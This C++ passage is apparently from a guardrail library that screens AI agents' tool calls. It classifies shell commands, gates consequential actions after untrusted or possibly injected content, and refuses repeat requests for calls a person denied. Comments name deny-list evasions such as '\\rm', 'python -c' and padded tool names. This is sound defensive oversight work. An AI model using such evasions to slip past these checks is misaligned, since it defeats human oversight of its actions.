    const bool provenance_trusted =
        std::find(trust_reducing_from.begin(), trust_reducing_from.end(),
                  ctx.tool_provenance) != trust_reducing_from.end();
    // Argument-inspection mode (§5b): classify the command string, not the tool
    // name. A consumer that vouches read-only for this call (explicit
    // toolReadOnly: true) from a trusted provenance suppresses the pattern
    // classification entirely. Untrusted provenances cannot suppress argRules.
    const bool consumer_vouches_read_only =
        ctx.tool_read_only.has_value() && *ctx.tool_read_only && provenance_trusted;
    if (!consumer_vouches_read_only) {
        for (const auto& ar : arg_rules) {
            if (ar.tool != ctx.tool_name || !ctx.args.is_object()) continue;
            if (!ctx.args.contains(ar.arg_field) || !ctx.args[ar.arg_field].is_string()) continue;
#if CURBLANE_HAS_SHELL_CLASSIFIER
            if (ar.classifier || ar.path) {
                detail::ShellVerdict sv;
                if (ar.path) {
                    // the working tree the host names is a risk-reducing hint: believed only from a trusted provenance
                    const std::string& raw = ctx.args[ar.arg_field].get_ref<const std::string&>();
                    sv = detail::ClassifyPath(provenance_trusted ? RelativeToWorkingDir(raw, ctx.tool_working_dir) : raw,
                                              ar.path_write);
                } else {
                    sv = ClassifyForHost(ctx.args[ar.arg_field].get_ref<const std::string&>(), ar, ctx, provenance_trusted);
                }
                ApplyProtectedPaths(sv, approval.protected_paths);
                // Said on a pass too: another check may ask about this call, and `alignment.neverResolveShellClasses` goes by it.
                DescribeShell(sv, passed);
                if (AutoApproved(approval, sv)) return passed;
                if (!approval.always && !ctx.turn_had_suspicious) return passed;
                if (!approval.always && sv.cls == detail::ShellClass::kEgress) break;   // `exfil`'s concern
                const bool tight_fs = ctx.tool_fs_scope == "none" || ctx.tool_fs_scope == "workspace";
                Verdict v;
                // Asked for every turn, the host wants a person: a tight sandbox does not stand in for one.
                v.action = !gate_escalate ? Action::kFlag
                           : approval.always ? Action::kEscalate
                           : tight_fs ? Action::kFlag : Action::kEscalate;
                std::string why;
                for (std::size_t i = 0; i < sv.reasons.size() && i < 6; ++i) why += (i ? "; " : "") + sv.reasons[i];
                v.reason = "\"" + ctx.tool_name + "\" would run a command that is " + detail::ShellClassName(sv.cls) +
                           (why.empty() ? std::string() : ": " + why) +
                           (approval.always ? std::string() : " (suspicious untrusted content was in scope this turn)");
                v.check_id = "destructive";
                DescribeShell(sv, v);
                if (sv.rewritable) {
                    v.rewrite = true;
                    v.reason += ". The command may well be safe, but it cannot be shown to be: write it again without that "
                                "construct (plain commands, no substitutions, loops or unusual quoting) and run it again";
                }
                v.annotations = sv.reasons;
                if (v.action == Action::kFlag) v.annotations.insert(v.annotations.begin(), v.reason);
                return v;
            }
#endif
            const CmdClass k = ClassifyCommand(ctx.args[ar.arg_field].get_ref<const std::string&>(), ar);
            if (k == CmdClass::kReadOnly) return Verdict::Pass();  // safe even on a suspicious turn
            // An UNRECOGNISED command is treated as state-changing: the tables
            // are a deny-list of known-mutating verbs, and failing to match one
            // (`\rm`, `python -c`, `git -C . push`) is not evidence of safety.
            if (k == CmdClass::kMutating || k == CmdClass::kUnknown || k == CmdClass::kOpaque) {
                // Gate a state-changing command only when the turn is suspicious
                // (§5b: gating every one makes a CLI agent unusable). Downgrade
                // to `flag` when the sandbox bounds the blast radius, or when
                // the destructive approval gate is off.
                if (!ctx.turn_had_suspicious) return Verdict::Pass();
                const bool tight_fs = ctx.tool_fs_scope == "none" ||
                                      ctx.tool_fs_scope == "workspace";
                Verdict v;
                v.action = (tight_fs || !gate_escalate) ? Action::kFlag : Action::kEscalate;
                v.reason = "\"" + ctx.tool_name + "\" was asked to run a state-changing "
                           "shell command while suspicious untrusted content was in "
                           "scope this turn";
                v.check_id = "destructive";
                if (v.action == Action::kFlag) v.annotations = {v.reason};
                return v;
            }
            break;  // kEgress: `exfil`'s concern; first match wins
        }
    }
    // A name longer than any real tool's is not run through the rules' regular expressions (see SearchShort). Not
    // being able to check it is not evidence that it is harmless: a padded `mcp:...:delete_all` must not pass.
    if (!rules.empty() && ctx.tool_name.size() > kLongestToolName) {
        Verdict v;
        v.action = gate_escalate ? Action::kEscalate : Action::kFlag;
        v.reason = "the tool name is too long to check against the destructive rules";
        v.check_id = "destructive";
        if (v.action == Action::kFlag) v.annotations = {v.reason};
        return v;
    }
    // Rules match whole words of the name; a camelCase name (`deleteRepo`) is also tried with its words separated.
    const std::string words = SeparateCamelCase(ctx.tool_name);
    for (const auto& rule : rules) {
        if (SearchShort(ctx.tool_name, rule.re) || (words != ctx.tool_name && SearchShort(words, rule.re))) {
            Verdict v;
            // With the destructive approval gate off, a rule that would escalate
            // is downgraded to a flag; `block` rules are never downgraded.
            v.action = (rule.action == Action::kEscalate && !gate_escalate)
                           ? Action::kFlag
                           : rule.action;
            v.reason = rule.reason;
            v.check_id = "destructive";
            if (v.action == Action::kFlag) v.annotations = {rule.reason};
            v.shell_class = passed.shell_class;
            v.shell_writes = passed.shell_writes;
            v.shell_removes = passed.shell_removes;
            v.shell_write_kinds = passed.shell_write_kinds;
            v.shell_runs_code = passed.shell_runs_code;
            return v;
        }
    }
    return passed;
}

Verdict ToolGateCheck(const CheckContext& ctx, const ToolGateConfig& cfg,
                      const std::vector<std::string>& arg_rule_tools) {
    const bool explicit_consequential =
        ctx.tool_consequential.has_value() && *ctx.tool_consequential;

    // A tool covered by an `argRules` entry (a shell/CLI tool) is owned by the
    // command-string classifier in `destructive` / `exfil` — gating every one
    // of its calls on a suspicious turn is exactly what §5b says not to do.
    // Defer, unless the consumer attached an explicit consequentialHint.
    if (!explicit_consequential &&
        std::find(arg_rule_tools.begin(), arg_rule_tools.end(), ctx.tool_name) !=
            arg_rule_tools.end()) {
        return Verdict::Pass();
    }

    const bool provenance_trusted =
        std::find(cfg.trust_reducing_from.begin(), cfg.trust_reducing_from.end(),
                  ctx.tool_provenance) != cfg.trust_reducing_from.end();

    // Not consequential -> pass. A `readOnly:true` claim is only believed from
    // a trusted provenance; otherwise (untrusted claim, no hints, or an
    // explicit non-readonly) fall through to the pessimistic default.
    const bool trusted_read_only =
        ctx.tool_read_only.has_value() && *ctx.tool_read_only && provenance_trusted;
    if (trusted_read_only && !explicit_consequential) return Verdict::Pass();

    // An MCP tool that explicitly declares itself mutating-but-not-destructive
    // *and* closed-world is non-consequential -- but that is a bundle of
    // risk-*reducing* claims, so believe it only from a trusted provenance.
    // Unannotated openWorld defaults to "yes" per the MCP spec, so require it
    // present and false, not merely absent.
    const bool mcp_non_consequential =
        provenance_trusted &&
        ctx.tool_read_only.has_value() && !*ctx.tool_read_only &&
        ctx.tool_destructive.has_value() && !*ctx.tool_destructive &&
        ctx.tool_open_world.has_value() && !*ctx.tool_open_world;
    if (mcp_non_consequential && !explicit_consequential) return Verdict::Pass();

    // Consequential. Only gate when there's a reason to.
    const bool untrusted_in_scope =
        ctx.turn_had_untrusted || ctx.turn_had_suspicious ||
        (ctx.history && std::any_of(ctx.history->steps.begin(), ctx.history->steps.end(), [](const TrajectoryStep& s) {
             return s.kind == TrajectoryStep::Kind::kToolResult;
         }));
    if (cfg.when == "suspicious" && !ctx.turn_had_suspicious) return Verdict::Pass();
    if (cfg.when == "untrusted" && !untrusted_in_scope) return Verdict::Pass();
    // "provenance": the host's own flags (non-web untrusted content, a detector's suspicion) always count. A page counts
    // when the recorder says someone else wrote text in it or cannot vouch for it. A tool that declares itself
    // consequential (an explicit hint, e.g. a payment) asks after any page was read, whatever the label says: a clean
    // label is no reason to stop asking about the actions that matter most, since text the page's own script wrote
    // can be an injection too. The session history is not consulted: a web tool result sits in it whatever its label.
    const PageProvenance& page = ctx.page_provenance;
    const bool page_asks = page.present && (page.CarriesOthersText() || page.Doubtful());
    if (cfg.when == "provenance" && !(ctx.turn_had_untrusted || ctx.turn_had_suspicious || page_asks ||
                                      (explicit_consequential && page.present)))
        return Verdict::Pass();

    Action action = cfg.action;
    if (ctx.tool_provenance == "webmcp" && !explicit_consequential) {
        action = cfg.webmcp_action;
    }
    // Containment downgrade: where the sandbox makes the *mechanical* risk
    // impossible, don't escalate. Never downgrades an explicit
    // consequentialHint (a real-world consequence, not a socket/FS one).
    if (cfg.containment_downgrades && !explicit_consequential && action == Action::kEscalate) {
        const bool reaches_out = ctx.tool_open_world.has_value() && *ctx.tool_open_world;
        const bool no_network = ctx.tool_network == "none";
        const bool tight_fs = ctx.tool_fs_scope == "none" || ctx.tool_fs_scope == "workspace";
        if ((reaches_out && no_network) || (!reaches_out && tight_fs && no_network)) {
            action = Action::kFlag;
        }
    }

    Verdict v;
    v.action = action;
    v.check_id = "tool-gate";
    v.reason = ctx.turn_had_suspicious ? "a consequential tool call was requested while suspicious "
                                         "untrusted content was in scope this turn"
               : (cfg.when == "provenance" && page.present && page.CarriesOthersText())
                   ? "a consequential tool call was requested after a page with text written by another party came in"
               : (cfg.when == "provenance" && page.present && page.Doubtful())
                   ? "a consequential tool call was requested after a page the recorder could not vouch for came in"
               : (cfg.when == "provenance" && page.present && !ctx.turn_had_untrusted)
                   ? "a consequential tool call was requested after a page was read"
               : untrusted_in_scope    ? "a consequential tool call was requested after untrusted content came in"
                                       : "a consequential tool call was requested";
    if (action == Action::kFlag) v.annotations = {v.reason};
    return v;
}

}  // namespace

std::vector<std::string> ArgRuleTools(const nlohmann::json& destructive_cfg, const nlohmann::json& exfil_cfg) {
    std::vector<std::string> tools;
    for (const auto& ar : ParseArgRules(destructive_cfg)) tools.push_back(ar.tool);
    for (const auto& ar : ParseArgRules(exfil_cfg))
        if (std::find(tools.begin(), tools.end(), ar.tool) == tools.end()) tools.push_back(ar.tool);
    return tools;
}

CheckFn MakeExfilCheck(const nlohmann::json& exfil_cfg, std::shared_ptr<const RegionalDetectors> detector) {
    // shared_ptr keeps the closure's copy/move ctor noexcept, instead of
    // copying the config's regex vectors (the actual source of the escape warning).
    ExfilConfig exfil = BuildExfilConfig(exfil_cfg);
    exfil.detector = std::move(detector);   // the same types the pii check uses
    auto ecfg = std::make_shared<const ExfilConfig>(std::move(exfil));
    return [ecfg = std::move(ecfg)](const CheckContext& c) { return ExfilCheck(c, *ecfg); };
}

std::vector<std::string> ParseTrustFrom(const nlohmann::json& destructive_cfg, const nlohmann::json& tool_gate_cfg) {
    std::vector<std::string> trust_from = {"first-party", "webmcp"};
    for (const auto* cfg : {&destructive_cfg, &tool_gate_cfg}) {
        if (cfg->is_object() && cfg->contains("trustReducingHintsFrom") && (*cfg)["trustReducingHintsFrom"].is_array()) {
            trust_from.clear();
            for (const auto& p : (*cfg)["trustReducingHintsFrom"])
                if (p.is_string()) trust_from.push_back(p.get<std::string>());
            break;
        }
    }
    return trust_from;
}

CheckFn MakeDecisionsCheck() {
    return [](const CheckContext& ctx) {
        if (ctx.checkpoint != Checkpoint::kToolCall || !ctx.history) return Verdict::Pass();
        const std::string d = CallDigest(ctx.tool_name, ctx.args);
        for (const auto& s : ctx.history->steps) {
            if (s.kind != TrajectoryStep::Kind::kToolCall || s.digest != d || s.decision != "denied") continue;
            // Asking again is how a person is worn down (or how an agent works around a refusal): the answer stands.
            Verdict v;
            v.check_id = "decisions";
            v.action = Action::kBlock;
            v.reason = "the person refused this exact call earlier in the conversation; it is refused again, not asked";
            v.replacement = "[tool call refused: the person already refused this exact call; do not ask for it again]";
            return v;
        }
        return Verdict::Pass();
    };
}

namespace {

#if CURBLANE_HAS_SHELL_CLASSIFIER
// The shell command of `ctx`, when an argRules classifier entry covers its tool.
const ArgRule* ShellRuleFor(const CheckContext& ctx, const std::vector<ArgRule>& rules, std::string* command) {
    for (const auto& ar : rules) {
        if (ar.tool != ctx.tool_name || !ar.classifier || ar.path) continue;
        if (!ctx.args.is_object() || !ctx.args.contains(ar.arg_field) || !ctx.args[ar.arg_field].is_string()) continue;
        *command = ctx.args[ar.arg_field].get<std::string>();
        return &ar;
    }
    return nullptr;
}

// Short, for a label a UI shows in a dropdown (VS Code: "Allow `git push …` in this Session"); the description says more.
std::string ClassWords(detail::ShellClass c) {
    switch (c) {
        case detail::ShellClass::kWriteLocal: return "project file changes";
        case detail::ShellClass::kEgress: return "network commands";
        default: return detail::ShellClassName(c);
    }
}

// What a class rule covers, in a sentence for the description.
std::string ClassCovers(detail::ShellClass c) {
    switch (c) {
        case detail::ShellClass::kWriteLocal: return "Commands that only create or change files in the project";
        case detail::ShellClass::kEgress: return "Commands that only reach the network, uploads included,";
        default: return std::string("Commands classed ") + detail::ShellClassName(c);
    }
}

// `destructive.allow`: rules the host saved for good (VS Code's "Always Allow"), in the policy.
std::vector<ApprovalRule> PolicyApprovalRules(const nlohmann::json& destructive_cfg) {
    std::vector<ApprovalRule> out;
    if (!destructive_cfg.is_object() || !destructive_cfg.contains("allow") || !destructive_cfg["allow"].is_array()) return out;
    for (const auto& e : destructive_cfg["allow"]) {
        if (!e.is_object()) continue;
        nlohmann::json j = {{"tool", Get(e, "tool", std::string("*"))}};
        if (e.contains("exact")) {
            j["kind"] = "exact";
            j["command"] = e["exact"];
        } else if (e.contains("prefix")) {
            j["kind"] = "prefix";
            j["prefix"] = e["prefix"];
            j["max_class"] = Get(e, "maxClass", std::string("unknown"));
        } else {
            j["kind"] = "class";
            j["max_class"] = e.contains("class") ? e["class"] : nlohmann::json();
        }
        ApprovalRule r;
        if (ApprovalRule::FromJson(j, &r)) out.push_back(std::move(r));
    }
    return out;
}
#endif  // CURBLANE_HAS_SHELL_CLASSIFIER

}  // namespace

nlohmann::json ApprovalOptions(const CheckContext& ctx, const nlohmann::json& destructive_cfg,
                               const nlohmann::json& tool_gate_cfg, bool broad) {
    (void)tool_gate_cfg;
    // Every answer the person may give, in the order a UI shows them (VS Code: a primary "Allow" button, the rest in
    // its dropdown, then "Deny"). Each is self-contained: hand the chosen one back to Session::Answer / the decision
    // endpoint as it is. An "always" answer carries `policy`: the entry the host saves (in the workspace's or the
    // user's settings, its choice) and merges into `destructive.allow`; curblane keeps nothing past the conversation.
    nlohmann::json allow_more = nlohmann::json::array();   // between "Allow" and "Deny"
    const auto option = [](const char* id, const char* kind, const char* scope, std::string label, std::string description) {
        return nlohmann::json{{"id", id}, {"decision", "approved"}, {"kind", kind}, {"scope", scope},
                              {"label", std::move(label)}, {"description", std::move(description)}};
    };
    const auto finish = [&]() {
        nlohmann::json out = nlohmann::json::array();
        nlohmann::json once = option("allow-once", "once", "once", "Allow", "Run this call now; ask again next time.");
        once["primary"] = true;
        out.push_back(std::move(once));
        out.push_back(option("allow-exact", "exact", "conversation", "Allow this exact call in this conversation",
                             "The identical call is not asked about again in this conversation."));
        for (auto& o : allow_more) out.push_back(std::move(o));
        out.push_back({{"id", "deny"}, {"decision", "denied"}, {"kind", "once"}, {"scope", "conversation"},
                       {"label", "Deny"},
                       {"description", "Do not run it. The identical call is refused, without asking, for the rest of "
                                       "this conversation."}});
        return out;
    };
    if (!broad || ctx.checkpoint != Checkpoint::kToolCall) return finish();
#if !CURBLANE_HAS_SHELL_CLASSIFIER
    (void)destructive_cfg;   // without the classifier a call can only be approved once or exactly
#else
    std::string command;
    const auto rules = ParseArgRules(destructive_cfg);
    const ArgRule* ar = ShellRuleFor(ctx, rules, &command);
    if (!ar) return finish();
    const detail::ShellClass whole = detail::ClassifyShell(command, ar->dialect).cls;
    if (whole > detail::ShellClass::kEgress) return finish();   // deletes, privilege, code: this call, this conversation
    {
        nlohmann::json o = option("allow-exact-always", "exact", "always", "Always allow this exact command",
                                  "Save a rule: this exact command is not asked about again, in any conversation.");
        o["policy"] = {{"destructive", {{"allow", nlohmann::json::array({{{"tool", ctx.tool_name}, {"exact", command}}})}}}};
        allow_more.push_back(std::move(o));
    }
    const auto parts = detail::SplitForApproval(command, ar->dialect);
    if (parts.empty()) return finish();
    const auto aa = ParseShellApproval(destructive_cfg).auto_approve;
    std::map<std::string, detail::ShellClass> prefixes;   // the parts the rules would ask about, by prefix
    std::vector<detail::ShellClass> classes;
    bool prefixable = true;
    for (const auto& p : parts) {
        if (std::find(aa.begin(), aa.end(), p.cls) != aa.end()) continue;
        if (p.cls > detail::ShellClass::kEgress) return finish();
        if (p.prefix.empty()) prefixable = false;
        else prefixes[p.prefix] = std::max(prefixes[p.prefix], p.cls);
        if (std::find(classes.begin(), classes.end(), p.cls) == classes.end()) classes.push_back(p.cls);
    }
    if (classes.empty()) return finish();
    if (prefixable && !prefixes.empty() && prefixes.size() <= 5) {
        nlohmann::json rs = nlohmann::json::array(), saved = nlohmann::json::array();
        std::string names, caps;
        for (const auto& [prefix, cls] : prefixes) {
            rs.push_back(ApprovalRule{ctx.tool_name, "prefix", prefix, detail::ShellClassName(cls), "", false}.ToJson());
            saved.push_back({{"tool", ctx.tool_name}, {"prefix", prefix}, {"maxClass", detail::ShellClassName(cls)}});
            names += (names.empty() ? "" : ", ") + std::string("`") + prefix + " …`";
            caps += (caps.empty() ? "" : ", ") + std::string(detail::ShellClassName(cls));
        }
        const std::string covers = "Later " + names + " commands are not asked about while they do no more than this "
                                   "one (" + caps + "); one that does more, such as a forced push or a delete, is.";
        nlohmann::json conv = option("allow-prefix", "prefix", "conversation", "Allow " + names + " in this conversation",
                                     covers);
        conv["rules"] = rs;
        allow_more.push_back(std::move(conv));
        nlohmann::json always = option("allow-prefix-always", "prefix", "always", "Always allow " + names,
                                       "Save a rule. " + covers);
        always["rules"] = rs;
        always["policy"] = {{"destructive", {{"allow", saved}}}};
        allow_more.push_back(std::move(always));
    }
    // "every command of this kind": one class, and only one that does not touch what exists outside the project
    if (classes.size() == 1 && (classes[0] == detail::ShellClass::kEgress || classes[0] == detail::ShellClass::kWriteLocal)) {
        const ApprovalRule r{ctx.tool_name, "class", "", detail::ShellClassName(classes[0]), "", false};
        const std::string what = ClassWords(classes[0]);
        const std::string covers = ClassCovers(classes[0]) +
                                   " are not asked about; anything that deletes, changes the system or runs "
                                   "downloaded code still is.";
        nlohmann::json conv = option("allow-class", "class", "conversation", "Allow " + what + " in this conversation",
                                     covers);
        conv["rules"] = nlohmann::json::array({r.ToJson()});
        allow_more.push_back(std::move(conv));
        nlohmann::json always = option("allow-class-always", "class", "always", "Always allow " + what,
                                       "Save a rule. " + covers);
        always["rules"] = nlohmann::json::array({r.ToJson()});
        always["policy"] = {{"destructive", {{"allow", nlohmann::json::array({{{"tool", ctx.tool_name},
                                                                               {"class", detail::ShellClassName(classes[0])}}})}}}};
        allow_more.push_back(std::move(always));
    }
#endif
    return finish();
}

bool ApprovalRulesCover(const CheckContext& ctx, const nlohmann::json& destructive_cfg, const nlohmann::json& tool_gate_cfg,
                        const std::vector<ApprovalRule>& conversation_rules, bool with_policy_rules, std::string* which) {
    (void)tool_gate_cfg;
#if !CURBLANE_HAS_SHELL_CLASSIFIER
    // what a rule may cover is the classifier's to say: without it, the person is asked
    (void)ctx;
    (void)destructive_cfg;
    (void)conversation_rules;
    (void)with_policy_rules;
    (void)which;
    return false;
#else
    std::vector<ApprovalRule> rules = conversation_rules;
    if (with_policy_rules)
        for (auto& r : PolicyApprovalRules(destructive_cfg)) rules.push_back(std::move(r));
    if (rules.empty()) return false;
    std::string command;
    const auto arg_rules = ParseArgRules(destructive_cfg);
    const ArgRule* ar = ShellRuleFor(ctx, arg_rules, &command);
    if (!ar) return false;
    // nothing beyond egress anywhere in the line (a substitution, the metadata service, a write outside the tree)
    if (detail::ClassifyShell(command, ar->dialect).cls > detail::ShellClass::kEgress) return false;
    for (const auto& r : rules)   // "Always allow this exact command"
        if (r.kind == "exact" && (r.tool == "*" || r.tool == ctx.tool_name) && r.command == command) {
            if (which) *which = "this exact command";
            return true;
        }
    const auto parts = detail::SplitForApproval(command, ar->dialect);
    if (parts.empty()) return false;
    const auto aa = ParseShellApproval(destructive_cfg).auto_approve;
    std::string used;
    for (const auto& p : parts) {
        if (std::find(aa.begin(), aa.end(), p.cls) != aa.end()) continue;
        bool covered = false;
        for (const auto& r : rules) {
            if (r.tool != "*" && r.tool != ctx.tool_name) continue;
            detail::ShellClass cap;
            if (!ParseShellClass(r.max_class, &cap)) continue;
            if ((r.kind == "prefix" && !p.prefix.empty() && r.prefix == p.prefix && p.cls <= cap) ||
                (r.kind == "class" && p.cls == cap)) {
                covered = true;
                const std::string what = r.kind == "prefix" ? "`" + r.prefix + " …`" : "every " + r.max_class + " command";
                if (used.find(what) == std::string::npos) used += (used.empty() ? "" : ", ") + what;
                break;
            }
        }
        if (!covered) return false;
    }
    if (used.empty()) return false;   // nothing needed covering: not this function's call to make
    if (which) *which = std::move(used);
    return true;
#endif
}

CheckFn MakeDestructiveCheck(const nlohmann::json& destructive_cfg, const nlohmann::json& tool_gate_cfg,
                             bool gate_escalate) {
    auto rules = BuildDestructiveRules(destructive_cfg);
    auto arg_rules = ParseArgRules(destructive_cfg);
    std::vector<std::string> trust_from = ParseTrustFrom(destructive_cfg, tool_gate_cfg);
    // Closure only moves std::vectors (always noexcept regardless of element
    // type); the flagged "throwing move ctor" is a clang-tidy false positive.
    ShellApproval approval = ParseShellApproval(destructive_cfg);
    return [rules = std::move(rules),                    // NOLINT(bugprone-exception-escape)
            arg_rules = std::move(arg_rules), gate_escalate,
            trust_from = std::move(trust_from), approval = std::move(approval)](const CheckContext& c) {
        return DestructiveCheck(c, rules, arg_rules, gate_escalate, trust_from, approval);
    };
}

CheckFn MakeToolGateCheck(const nlohmann::json& tool_gate_cfg, std::vector<std::string> arg_rule_tools,
                          bool judge_resolves) {
    auto gcfg = std::make_shared<const ToolGateConfig>(BuildToolGateConfig(tool_gate_cfg, judge_resolves));
    auto gate_tools = std::make_shared<const std::vector<std::string>>(std::move(arg_rule_tools));
    return [gcfg = std::move(gcfg), gate_tools = std::move(gate_tools)](const CheckContext& c) {
        return ToolGateCheck(c, *gcfg, *gate_tools);
    };
}

CheckFn MakeProvenanceCheck(const nlohmann::json& provenance_cfg) {
    const std::string name = Get(provenance_cfg, "action", std::string("escalate"));
    const Action action = name == "block" ? Action::kBlock : name == "flag" ? Action::kFlag : Action::kEscalate;
    return [action](const CheckContext& c) {
        if (c.checkpoint != Checkpoint::kToolCall) return Verdict::Pass();
        return TaintedValueVerdict(c, action, "provenance");
    };
}

}  // namespace checks
}  // namespace curblane
